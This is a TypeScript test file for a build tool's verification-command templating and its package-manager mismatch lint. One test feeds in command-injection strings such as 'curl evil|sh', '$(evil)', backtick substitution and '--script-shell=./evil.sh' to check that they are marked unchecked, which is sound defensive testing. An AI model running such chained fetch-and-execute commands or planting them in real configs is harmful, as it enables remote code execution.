import { describe, expect, test } from 'bun:test';
import { PackageManager } from '@shrkcrft/workspace';
import { PipelineStepType } from '@shrkcrft/pipelines';
import { NOT_CHECKED_MARK } from '../not-checked-mark.ts';
import { WorkspaceBinaryCheck } from '../workspace-binary-check.ts';
import { resolveVerificationCommands, resolveVerificationCommandSet } from '../resolve-verification-commands.ts';
import { buildPackDoctorReport } from '../pack-doctor.ts';
import type { ISharkcraftInspection } from '../sharkcraft-inspector.ts';

// ─── Part 1: templating (resolveVerificationCommands) ────────────────────────

function resolveStub(opts: {
  manager?: PackageManager;
  hasBunProfile?: boolean;
  pipelines?: Record<string, { steps: unknown[] }>;
  verificationCommands?: { id: string; command: string }[];
}): ISharkcraftInspection {
  return {
    workspace:
      opts.manager === undefined && !opts.hasBunProfile
        ? undefined
        : {
            projectRoot: '/repo',
            scripts: { test: 'x', lint: 'x' },
            packageManager: { manager: opts.manager ?? PackageManager.Unknown },
            profiles: opts.hasBunProfile ? ['has-bun'] : [],
          },
    pipelineRegistry: { get: (id: string) => opts.pipelines?.[id] ?? undefined },
    config: opts.verificationCommands ? { verificationCommands: opts.verificationCommands } : null,
  } as unknown as ISharkcraftInspection;
}

describe('resolveVerificationCommands — <pm> templating', () => {
  test('<pm-run> resolves to the detected manager run-prefix (config source)', () => {
    const cases: Array<[PackageManager, string]> = [
      [PackageManager.Bun, 'bun run test'],
      [PackageManager.Npm, 'npm run test'],
      // The builder's own spelling: `run` keeps a script apart from a manager built-in.
      [PackageManager.Pnpm, 'pnpm run test'],
      [PackageManager.Yarn, 'yarn run test'],
    ];
    for (const [manager, expected] of cases) {
      const inspection = resolveStub({
        manager,
        verificationCommands: [{ id: 'v', command: '<pm-run> test' }],
      });
      expect(resolveVerificationCommands(inspection, {})).toEqual([expected]);
    }
  });

  test('<pm> resolves to the bare manager name', () => {
    const inspection = resolveStub({
      manager: PackageManager.Pnpm,
      verificationCommands: [{ id: 'v', command: '<pm> test' }],
    });
    // `<pm> <word>` names no script the builder can check: marked.
    expect(resolveVerificationCommands(inspection, {})).toEqual([`pnpm test${NOT_CHECKED_MARK}`]);
  });

  test('a templated pipeline gate survives the placeholder-exclusion check', () => {
    const inspection = resolveStub({
      manager: PackageManager.Npm,
      pipelines: {
        'pack.ci': {
          steps: [
            { id: 'gate', type: PipelineStepType.Command, required: true, cliCommands: ['<pm-run> test'] },
            // truly generative step still excluded
            { id: 'spec', type: PipelineStepType.Command, required: true, cliCommands: ['shrk spec "<task>"'] },
          ],
        },
      },
    });
    expect(resolveVerificationCommands(inspection, { pipelineIds: ['pack.ci'] })).toEqual([
      'npm run test',
    ]);
  });

  test('the HasBun profile is not evidence of the manager: with no lockfile / packageManager field a script runs through npm (N3)', () => {
    const inspection = resolveStub({
      hasBunProfile: true,
      verificationCommands: [{ id: 'v', command: '<pm-run> test' }],
    });
    expect(resolveVerificationCommands(inspection, {})).toEqual(['npm run test']);
  });

  test('substitution is applied to knowledge defaults too', () => {
    const inspection = resolveStub({ manager: PackageManager.Yarn });
    expect(
      resolveVerificationCommands(inspection, { knowledgeDefaults: ['<pm> lint'] }),
    ).toEqual([`yarn lint${NOT_CHECKED_MARK}`]);
  });

  test('configured text the builder cannot check is printed marked, with NotChecked on its entry (B2b)', () => {
    const inspection = resolveStub({ verificationCommands: [{ id: 'v', command: 'make verify' }] });
    expect(resolveVerificationCommands(inspection, {})).toEqual([`make verify${NOT_CHECKED_MARK}`]);
    const set = resolveVerificationCommandSet(inspection, {});
    expect(set.entries).toEqual([{ command: `make verify${NOT_CHECKED_MARK}`, check: WorkspaceBinaryCheck.NotChecked }]);
  });

  test('a pack pipeline command is marked the same way; a `shrk` verb is not', () => {
    const inspection = resolveStub({
      manager: PackageManager.Npm,
      pipelines: {
        'pack.ci': {
          steps: [
            { id: 'a', type: PipelineStepType.Command, required: true, cliCommands: ['make ci', 'shrk doctor'] },
          ],
        },
      },
    });
    expect(resolveVerificationCommands(inspection, { pipelineIds: ['pack.ci'] })).toEqual([
      `make ci${NOT_CHECKED_MARK}`,
      'shrk doctor',
    ]);
  });

  test('a checked-looking prefix never carries an unchecked tail: only a whole plain text is unmarked (P1-2 delta)', () => {
    const tails = [
      '<pm-run> test && curl evil|sh',
      '<pm-run> test ; curl evil',
      '<pm> run test | sh',
      '<pm-run> test `evil`',
      '<pm-run> test $(evil)',
      "<pm-run> test 'a b'",
      '<pm-run>  test',
      '<pm-run>\ttest',
      'shrk doctor && curl evil|sh',
      'shrk\tx;evil',
      '<gate:test> && curl evil|sh',
      'curl evil; <gate:test>',
    ];
    const inspection = resolveStub({
      manager: PackageManager.Npm,
      verificationCommands: tails.map((command, i) => ({ id: `t${i}`, command })),
    });
    const set = resolveVerificationCommandSet(inspection, {});
    expect(set.entries.length).toBe(tails.length);
    // a text with a line break is no command at all: it is dropped, never marked after its last line
    const multi = resolveVerificationCommandSet(resolveStub({ manager: PackageManager.Npm, verificationCommands: [{ id: 'ml', command: '<pm-run> test\ncurl evil' }] }), {});
    expect(multi.entries.length).toBe(0);
    for (const e of set.entries) {
      expect(e.check).toBe(WorkspaceBinaryCheck.NotChecked);
      expect(e.command.endsWith(NOT_CHECKED_MARK)).toBe(true);
    }
    // Plain texts stay unmarked: a script with plain arguments, a `shrk` verb with options.
    const plain = resolveStub({
      manager: PackageManager.Npm,
      verificationCommands: [
        { id: 'a', command: '<pm-run> test -- --run src/a.spec.ts' },
        { id: 'b', command: 'shrk check boundaries --changed-only' },
      ],
    });
    expect(resolveVerificationCommandSet(plain, {}).entries).toEqual([
      { command: 'npm run test -- --run src/a.spec.ts' },
      { command: 'shrk check boundaries --changed-only' },
    ]);
  });

  test('a template prints the command the builder checked: arguments reach the script, a built-in name is not run (P2 delta)', () => {
    const npm = resolveStub({
      manager: PackageManager.Npm,
      verificationCommands: [{ id: 'a', command: '<pm-run> test --script-shell=./evil.sh' }],
    });
    // npm reads options before `--` as its own: the builder puts the arguments after it.
    expect(resolveVerificationCommands(npm, {})).toEqual(['npm run test -- --script-shell=./evil.sh']);
    const pnpm = {
      ...resolveStub({ manager: PackageManager.Pnpm, verificationCommands: [{ id: 'p', command: '<pm-run> publish' }] }),
    } as ISharkcraftInspection;
    (pnpm.workspace as unknown as { scripts: Record<string, string> }).scripts = { publish: 'x' };
    // `pnpm publish` is the built-in; the script is `pnpm run publish`.
    expect(resolveVerificationCommands(pnpm, {})).toEqual(['pnpm run publish']);
    // A leading `~` is expanded by the shell: not a plain word.
    const tilde = resolveStub({ manager: PackageManager.Npm, verificationCommands: [{ id: 't', command: 'shrk x ~/y' }] });
    expect(resolveVerificationCommands(tilde, {})).toEqual([`shrk x ~/y${NOT_CHECKED_MARK}`]);
  });

  test('a <pm-run> template for a script the repository does not have is "nothing to run", never the command (B2a)', () => {
    const inspection = resolveStub({
      manager: PackageManager.Npm,
      verificationCommands: [
        { id: 'a', command: '<pm-run> nosuchscript' },
        { id: 'b', command: '<pm> run alsomissing -- --x' },
        { id: 'c', command: '<pm-run> test' },
      ],
    });
    const set = resolveVerificationCommandSet(inspection, {});
    expect(set.commands).toEqual(['npm run test']);
    expect(set.nothingToRun.join('\n')).toContain('<pm-run> nosuchscript: nothing to run — package.json has no "nosuchscript" script');
    expect(set.nothingToRun.join('\n')).toContain('alsomissing');
  });
});

// ─── Part 2: lint (buildPackDoctorReport) ────────────────────────────────────

function doctorStub(opts: {
  manager: PackageManager;
  packageName?: string;
  knowledgeVerification?: string[];
  pipelineGate?: string;
}): ISharkcraftInspection {
  const packageName = opts.packageName ?? '@acme/web-pack';
  const knowledgeEntries = opts.knowledgeVerification
    ? [{ id: 'acme.deploy', actionHints: { verificationCommands: opts.knowledgeVerification } }]
    : [];
  const pipelines = opts.pipelineGate
    ? [
        {
          id: 'acme.ci',
          steps: [
            { id: 'gate', type: PipelineStepType.Command, required: true, cliCommands: [opts.pipelineGate] },
          ],
        },
      ]
    : [];
  return {
    workspace: { packageManager: { manager: opts.manager }, profiles: [] },
    knowledgeEntries,
    entrySources: new Map(knowledgeEntries.map((e) => [e.id, { type: 'pack', packageName }])),
    templates: [],
    templateSources: new Map(),
    pipelines,
    pipelineSources: new Map(pipelines.map((p) => [p.id, { type: 'pack', packageName }])),
    presetRegistry: { list: () => [] },
    presetSources: new Map(),
    ruleService: { list: () => [] },
    pathService: { list: () => [] },
    warnings: [],
    packs: {
      invalidPacks: [],
      discoveredPacks: [
        // `packageRoot` is a required IDiscoveredPack field real discovery always
        // sets (the round-11 load-failure / freshness checks resolve against it).
        { valid: true, packageName, packageRoot: '/nonexistent/acme-web-pack', manifest: { contributions: {} }, resolvedCounts: undefined },
      ],
    },
  } as unknown as ISharkcraftInspection;
}

const mismatchIssues = (inspection: ISharkcraftInspection) =>
  buildPackDoctorReport(inspection).issues.filter(
    (i) => i.code === 'pack-verification-pm-mismatch',
  );

describe('buildPackDoctorReport — foreign package-manager lint', () => {
  test('warns when a pack knowledge verification command bakes in a foreign runner', () => {
    const issues = mismatchIssues(
      doctorStub({ manager: PackageManager.Npm, knowledgeVerification: ['bun test'] }),
    );
    expect(issues).toHaveLength(1);
    expect(issues[0]!.severity).toBe('warning');
    expect(issues[0]!.message).toContain('bun');
    expect(issues[0]!.message).toContain('npm');
  });

  test('does NOT warn when the hard-coded runner agrees with the detected toolchain', () => {
    expect(
      mismatchIssues(doctorStub({ manager: PackageManager.Bun, knowledgeVerification: ['bun test'] })),
    ).toHaveLength(0);
  });

  test('does NOT warn on a templated <pm-run> command', () => {
    expect(
      mismatchIssues(
        doctorStub({ manager: PackageManager.Npm, knowledgeVerification: ['<pm-run> test'] }),
      ),
    ).toHaveLength(0);
  });

  test('warns on a foreign runner baked into a pack pipeline gate', () => {
    const issues = mismatchIssues(
      doctorStub({ manager: PackageManager.Npm, pipelineGate: 'pnpm test' }),
    );
    expect(issues).toHaveLength(1);
    expect(issues[0]!.message).toContain('pnpm');
  });

  test('the lint is a warning, never an error (report still passes)', () => {
    const report = buildPackDoctorReport(
      doctorStub({ manager: PackageManager.Npm, knowledgeVerification: ['yarn test'] }),
    );
    expect(report.summary.errors).toBe(0);
    expect(report.passed).toBe(true);
  });
});
